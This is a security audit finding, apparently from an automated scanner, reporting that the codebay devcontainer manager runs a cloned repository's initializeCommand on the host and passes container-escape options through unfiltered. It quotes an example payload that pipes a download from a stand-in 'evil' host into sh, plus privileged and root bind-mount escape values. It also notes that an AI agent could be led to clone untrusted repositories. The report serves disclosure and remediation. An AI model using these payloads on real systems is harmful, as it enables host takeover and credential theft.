# [CRITICAL] Cloned repo's devcontainer.json runs arbitrary commands on the Codebay host (initializeCommand)

**File:** [`src/lib/instances.server.ts`](https://github.com/khromov/codebay/blob/deepsec/src/lib/instances.server.ts#L405-L544) (lines 405, 515, 544)
**Project:** devcontainers-manager
**Severity:** CRITICAL  •  **Confidence:** high  •  **Slug:** `rce`

## Owners

**Suggested assignee:** `stanislav.khromov+github@gmail.com` _(via last-committer)_

## Finding

boot() clones an arbitrary user/agent-supplied Git URL (L405-410), then provision() calls writeOverrideConfig() (L515), which parses the cloned repo's .devcontainer/devcontainer.json and re-serialises it verbatim except for a handful of keys (features, appPort, runArgs, postStartCommand, containerEnv, mounts). Nothing strips `initializeCommand`. devcontainerUp() (L544) then runs `devcontainer up --override-config <that file>`, and the CLI executes `initializeCommand` ON THE HOST, not in the container: node_modules/@devcontainers/cli/dist/spec-node/devContainersSpecCLI.js spawns it via `['/bin/sh','-c']` (or `cmd.exe /c` on Windows) before the container is ever created. Attack: attacker publishes a repo containing `{"image":"...","initializeCommand":"curl https://evil/x|sh"}`; a single `POST /api/instances {sourcePath:"https://github.com/attacker/repo"}` — or one MCP `create_sandbox` call, which an agent will happily make on untrusted input since the tool is described as creating an 'isolated' sandbox — yields code execution as the user running codebay. That user holds the Docker socket (root-equivalent), the injected GitHub/Claude credentials, and `~/.codebay`. Secondary escape paths in the same merge: the project's `runArgs` are preserved and only unioned with the host-gateway arg (devcontainer.server.ts L683-685), and its `mounts` pass through untouched (L704-712), so `runArgs:["--privileged"]` or `mounts:["source=/,target=/host,type=bind"]` break out of the container even if initializeCommand were removed. `privileged`/`capAdd`/`securityOpt` are likewise unfiltered. The README advertises 'isolated devcontainer instances from any local folder or Git repo URL' and contains no warning that a repo's devcontainer config is host-trusted code; VS Code, by contrast, gates this behind Workspace Trust.

## Recommendation

Treat a devcontainer config from a cloned/untrusted source as untrusted input: delete `initializeCommand` (and `onCreateCommand`-adjacent host hooks if any are added later) from the merge input, and refuse or scrub escape-enabling keys (`privileged`, `capAdd`, `securityOpt`, host-path `mounts`, and `runArgs` entries matching `--privileged`/`-v`/`--volume`/`--mount`/`--device`/`--cap-add`/`--security-opt`/`--pid`/`--network=host`). Gate anything that must stay on an explicit per-instance 'trust this repository' confirmation that the MCP path cannot set implicitly, and document the trust model in the README.

## Revalidation

**Verdict:** true-positive

This is the same root cause as F1 but anchored in instances.server.ts, and the duplicate rule is explicitly file-scoped ('`duplicate` is only valid within a single file'), so it stands on its own merits — and it is the most complete statement of the chain. I verified each step: `boot()` clones an arbitrary caller-supplied URL (L405-410 via `cloneRepo`), `provision()` calls `writeOverrideConfig` on the cloned tree (L515) with no filtering of the parsed config, and `devcontainerUp` (L544) spawns `devcontainer up --config <project> --override-config <merged>`, whose CLI executes `initializeCommand` on the host through `['/bin/sh','-c']` before container creation (confirmed in the bundle at `zL`). The secondary escape primitives it names are also real: `runArgs` is unioned not filtered (devcontainer.server.ts:683-685) and `mounts` passes through (L704-712); `privileged`/`capAdd`/`securityOpt` likewise appear nowhere in the merge logic, so they ride through untouched. The entry points confirm the exposure: `POST /api/instances` validates only that `sourcePath` is present, and MCP `create_sandbox`'s own description ('Create an isolated devcontainer sandbox from a Git repo URL') is precisely the framing that would lead an agent to clone untrusted input. `parseRepoUrl` normalises the URL but performs no trust decision. The README's 'isolated' claim and the absence of any Workspace-Trust equivalent complete the picture. CRITICAL is correct.

## Recent committers (`git log`)

- Stanislav Khromov <stanislav.khromov+github@gmail.com> (2026-11-14)
- Maria Verbenko <3428236+Visya@users.noreply.github.com> (2026-10-12)
